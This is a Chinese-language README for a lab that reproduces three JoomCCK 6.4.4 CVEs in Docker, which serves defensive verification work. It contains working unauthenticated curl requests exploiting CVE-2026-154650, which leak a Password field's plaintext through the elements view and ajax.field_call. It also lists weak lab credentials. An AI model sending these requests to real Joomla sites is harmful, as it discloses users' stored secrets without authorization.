# JoomCCK 6.4.4 漏洞复现交付（第二组：CVE-2026-154650 / CVE-2026-154684 / CVE-2026-154685）

本目录是针对 Joomla 扩展 **JoomCCK 1.0–6.4.4** 三条公告的可复现环境 + 证据。
结论一览：**CVE-2026-154650 复现成功（PASS）**；**CVE-2026-154684、CVE-2026-154685 为 UNVERIFIED**
（两条都依赖付费的 JoomCCK **Extended** 字段包，官方免费 6.4.4 包里没有对应字段类，见各自报告）。
每条的结论写在 `REPORT-<ID>.md`，本文件只做导航。

## 目录

| 路径 | 说明 |
|---|---|
| `joomcck_6.4.4_r2.tar` | 镜像 tar（约 1.6GB，`docker load -i` 导入） |
| `MANIFEST.json` | 交付契约（镜像 digest、tar sha256/字节数、CVE 结论、nonce、pcap） |
| `REPORT-CVE-2026-154650.md` | elements 字段布局未授权读取 Password 字段明文 —— **PASS** |
| `REPORT-CVE-2026-154684.md` | Multi-level select / Geo 字段未认证 SQL 注入 —— **UNVERIFIED** |
| `REPORT-CVE-2026-154685.md` | Register 字段用户组选择提权 —— **UNVERIFIED** |
| `poc/cve-2026-154650.py` | 154650 的独立 PoC（末行 `REPRO_VERDICT: PASS ...`） |
| `poc/cve-2026-154684.py` | 154684 的尝试性 PoC（末行 `REPRO_VERDICT: UNVERIFIED ...`） |
| `poc/cve-2026-154685.py` | 154685 的尝试性 PoC（末行 `REPRO_VERDICT: UNVERIFIED ...`） |
| `evidence/CVE-2026-154650.pcap` | 84 帧真实抓包（含本次 nonce 与泄露出的明文） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源 |

## 镜像

- 导入（tar 校验和以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准，没有伴生 `.tar.sha256`）：
  ```bash
  sha256sum *.tar          # 应与 MANIFEST.json 的 tar_sha256 一致
  stat -c%s *.tar          # 应与 MANIFEST.json 的 tar_bytes 一致
  docker load -i *.tar
  docker images            # 查导入后的镜像名：joomcck:6.4.4-r2
  ```
  镜像 tag 为 `joomcck:6.4.4-r2`（构建时也按内部约定打了带 `<prefix>/` 的本地 tag，两者 digest 相同；
  `<prefix>` 见插件 `config.json` 的 `image_prefix`）。镜像 digest：
  `sha256:cc2b517f44dbb2db2536eb0d68e3521feab287b797511bb3cdddfcebccae97bf`。
- 内容：`debian:bookworm-slim` + apache2 2.4.72 + PHP 8.2（mod_php）+ MariaDB 10.11 + Joomla 5.4.12，
  官方免费包 `com_joomcck_v6.4.4_j4.zip`（**未改动**）与 `com_joomcck_v6.4.5_j4.zip`（修复版对照）。
  数据库（MariaDB datadir）随镜像落盘，无需外部 DB。
  - 本镜像是在已有的 JoomCCK 6.4.4/6.4.5 实验镜像上叠加一层**数据库种子**（构建文件在归档
    `_build/docker/`）：新增 `Vault Password`（passwd，字段 id=2，`allow_view=Registered`，
    `secret_word=JoomCCK-LabSecret-2026`）与一条公开记录 id=1（`Vault Entry`，其密码字段值加密存放，
    明文 `LAB-SECRET-PW-9f4c2a7e`）；另插了 3 行 Extended 字段类型的空壳字段（id=3/4/5：
    `multilevelselect`/`geo`/`register`），仅供两条 UNVERIFIED 的 PoC 演示「字段类不存在」用。
- 两个站点（同一镜像、两个 Apache 监听）：
  | 容器端口 | DocumentRoot | JoomCCK | 用途 |
  |---|---|---|---|
  | 80 | `/var/www/html` | **6.4.4** | 受害目标（Password 字段 id=2，记录 id=1） |
  | 8080 | `/var/www/html-fixed` | **6.4.5** | 修复版对照（同一条请求应被拒） |
- 启动（建议只绑 127.0.0.1；端口可自选）：
  ```bash
  docker run -d --name joomcck-r2-lab -p 127.0.0.1:18380:80 -p 127.0.0.1:18381:8080 joomcck:6.4.4-r2
  ```
  启动后约 5–10 秒才可用（entrypoint 先起 MariaDB 并等就绪，再起 Apache）。容器内不申请任何特权，
  不需要 `--privileged` / `--network host` / 额外 `--cap-add`。
- 默认凭据（实验用，**弱口令**，请勿原样用于任何对外环境）：
  - Joomla 超级管理员：`admin` / `JoomlaAdmin#2026`（后台 `/administrator/`）
  - 数据库：库 `joomla`（对照站 `joomla_fixed`），用户 `joomla` / `JoomlaLab2026`（仅 127.0.0.1）
  - 站点名：`JoomCCK Lab`（对照站 `JoomCCK Lab (patched 6.4.5)`）

## 一键验证

```bash
# 1) 服务可用（两站点首页 200）
docker run -d --name joomcck-r2-lab -p 127.0.0.1:18380:80 -p 127.0.0.1:18381:8080 joomcck:6.4.4-r2
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18380/index.php     # 200
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18381/index.php     # 200

# 2) CVE-2026-154650 触发（6.4.4 目标，未认证；页面正文出现密码字段明文）
curl -s --noproxy '*' \
  'http://127.0.0.1:18380/index.php?option=com_joomcck&view=elements&layout=field&id=2&func=_md5_decrypt&record=1&section_id=1' \
  | grep -o 'LAB-SECRET-PW-9f4c2a7e'
#   -> LAB-SECRET-PW-9f4c2a7e

# 2b) 同字段的 AJAX 入口（6.4.4，未认证）
curl -s --noproxy '*' \
  'http://127.0.0.1:18380/index.php?option=com_joomcck&task=ajax.field_call&field_id=2&func=_md5_decrypt&record_id=1'
#   -> {"success":1,"result":"LAB-SECRET-PW-9f4c2a7e"}

# 2c) 对照：匿名访客在正常记录页上看不到该字段；6.4.5 同一请求被拒
curl -s --noproxy '*' 'http://127.0.0.1:18380/index.php?option=com_joomcck&view=record&id=1&section_id=1' \
  | grep -c 'LAB-SECRET-PW-9f4c2a7e'        # -> 0
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'http://127.0.0.1:18381/index.php?option=com_joomcck&view=elements&layout=field&id=2&func=_md5_decrypt&record=1&section_id=1'
#   -> 404

# 3) CVE-2026-154684 / 154685（UNVERIFIED）：免费包没有 Extended 字段类
curl -s --noproxy '*' 'http://127.0.0.1:18380/index.php?option=com_joomcck&task=ajax.field_call&field_id=3&func=getList'
#   -> {"success":0,"error":"AJAX_FIELDNOTFOUND3"}   (multilevelselect)
curl -s --noproxy '*' 'http://127.0.0.1:18380/index.php?option=com_joomcck&task=ajax.field_call&field_id=4&func=getList'
#   -> {"success":0,"error":"AJAX_FIELDNOTFOUND4"}   (geo)
curl -s --noproxy '*' 'http://127.0.0.1:18380/index.php?option=com_joomcck&task=ajax.field_call&field_id=5&func=getInput'
#   -> {"success":0,"error":"AJAX_FIELDNOTFOUND5"}   (register)
curl -s --noproxy '*' 'http://127.0.0.1:18381/index.php?option=com_joomcck&task=ajax.field_call&field_id=3&func=getList'
#   -> {"success":0,"error":"Field not found"}        (6.4.5 对照)
```

带 nonce 绑定与抓包的严格复现（在交付目录里跑；需要本机 `dumpcap`；`KIT` = 插件 kit 目录）：

```bash
KIT=<plugin-root>/kit
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154650.py --cve CVE-2026-154650 \
    --target http://127.0.0.1:18380 \
    --capture-filter "tcp port 18380 or tcp port 18381" --iface lo \
    --project . --update-manifest
#  -> REPRO_VERIFY: PASS

# 两条 UNVERIFIED 的 PoC（不需要抓包；退出码 4）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154684.py --target http://127.0.0.1:18380 \
    --cve CVE-2026-154684 --project . --update-manifest   # -> REPRO_VERIFY: UNVERIFIED
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154685.py --target http://127.0.0.1:18380 \
    --cve CVE-2026-154685 --project . --update-manifest   # -> REPRO_VERIFY: UNVERIFIED
```

PoC 单独运行：`REPRO_NONCE=<你的 nonce> python3 poc/cve-2026-154650.py --target http://127.0.0.1:18380 --control http://127.0.0.1:18381`

## 已知现象（不是坏了）

- 容器启动需要 5–10 秒（MariaDB 先起）；首访 Joomla 首页可能略慢。
- `view=elements&layout=field` 在 6.4.4 上返回的是整页 HTML（Joomla 模板包裹），明文出现在 `<main>` 里；
  在 6.4.5 上同一请求是 HTTP 404 的 Joomla 错误页（`FieldDispatch` 判 `_md5_decrypt` 方法不可调用）。
- `task=ajax.field_call` 请求**不要加 `format=json`**：加了会被 Joomla 路由成
  `Invalid controller: name='ajax', format='json'`；不带 `format` 才会进 `JoomcckControllerAjax`。
- 6.4.4 的 `_md5_decrypt` 返回明文依赖字段 `params.secret_word` 非空（本环境设为
  `JoomCCK-LabSecret-2026`）；空 secret_word 在 Joomla 5 下会因 `getValue('config.secret')` 不存在抛错。
- 6.4.5 的 Password 字段在 Joomla 4/5 下改用 `$app->get('secret')` 取站点 secret；本环境字段有
  secret_word，所以两版都用同一个 secret_word 解密（这也是 6.4.5 对照能正常工作的原因）。
- 字段 id=1（Audio）来自基础镜像自带的旧种子，与本组三条无关；字段 id=3/4/5 是 Extended 类型空壳行。
- 两个站点共用同一个 MariaDB 实例（库 `joomla` / `joomla_fixed`）。
- 镜像里**没有** JoomCCK **Extended**（付费扩展包）：Multi-level select / Geo / Register 等字段的
  PHP 类不在免费包内，这就是 154684 / 154685 判 UNVERIFIED 的原因。

## 安全声明

- 镜像里的口令（`admin` / `JoomlaAdmin#2026`、DB `JoomlaLab2026`）是**实验弱口令**，没有任何加固。
- 这是一个**故意存在未授权信息泄露**的靶场镜像：**严禁**把 80 / 8080 端口暴露到公网或不可信网络；
  建议按上面的命令只绑定 `127.0.0.1`，用完 `docker rm -f joomcck-r2-lab`。
- 默认不要用 `docker run -P`（它会发布到宿主所有接口）。

## 边界：这个环境不展示什么

- 只证明了 JoomCCK **6.4.4 免费包**在 Joomla 5.4.12 + PHP 8.2 + MariaDB、配置了 Password 字段
  （`allow_view=Registered`，secret_word 非空）并有一条含密文记录的站点上，匿名访客可以通过
  `view=elements&layout=field`（以及 `task=ajax.field_call`）读出该记录的密码明文；6.4.5 同请求被拒。
- 没有验证 `task=field.call` 入口、其它字段类型的同类方法、未发布/受限记录、Joomla 4.x 等。
- **没有复现** CVE-2026-154684 / CVE-2026-154685：它们属于付费 JoomCCK Extended 字段包，官方免费
  6.4.4 / 6.4.5 发布包里没有 `geo` / `multilevelselect` / `register` 字段类（zip 条目清单与实测
  `AJAX_FIELDNOTFOUND` 均可复核）。
- 本轮是用户指定的 3 条 CVE 批量复现，不是单 CVE 种子，未触发 NVD / CVE.org 扩展检索（无候选文档）。
- 详见三份报告的 §2（前置条件）与 §7（没测/边界）。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-154650 | PASS | 84 | evidence/CVE-2026-154650.pcap | poc/cve-2026-154650.py | REPORT-CVE-2026-154650.md | unauth GET /index.php?option=com_joomcck&view=elements&layout=field&id=2&func=_md5_decrypt&record=1 returns HTTP 200 and prints the plaintext Password-field value LAB-SECRET-PW-9f4c2a7e (field allow_view=Registered; guest record page hides it); task=ajax.field_call&func=_md5_decrypt&record_id=1 also returns {"success":1,"result":"LAB-SECRET-PW-9f4c2a7e"}; patched 6.4.5 answers HTTP 404 without the marker and success=0 on ajax |
| CVE-2026-154684 | UNVERIFIED | - | - | poc/cve-2026-154684.py | REPORT-CVE-2026-154684.md | not reproducible on the free JoomCCK 6.4.4 package: field rows for the paid Extended types multilevelselect (id=3) and geo (id=4) were seeded, but every unauth call to task=ajax.field_call and view=elements&layout=field returns the dispatcher's 'AJAX_FIELDNOTFOUND' error (the class file components/com_joomcck/fields/<type>/<type>.php is absent from com_joomcck_v6.4.4_j4.zip; 6.4.5 control answers 'Field not found'), so no Multi-level select / Geo field method (and no SQL query) is ever reached |
| CVE-2026-154685 | UNVERIFIED | - | - | poc/cve-2026-154685.py | REPORT-CVE-2026-154685.md | not reproducible on the free JoomCCK 6.4.4 package: a field row for the paid Extended type register (id=5) was seeded, but every unauth call to task=ajax.field_call and view=elements&layout=field returns 'AJAX_FIELDNOTFOUND' (the class file components/com_joomcck/fields/register/register.php is absent from com_joomcck_v6.4.4_j4.zip; 6.4.5 control answers 'Field not found'), so the Register field's account-creation/user-group code is never reached (paid Extended package required) |

总计 3 条：PASS=1 FAIL=0 UNVERIFIED=2
<!-- STATUS:END -->
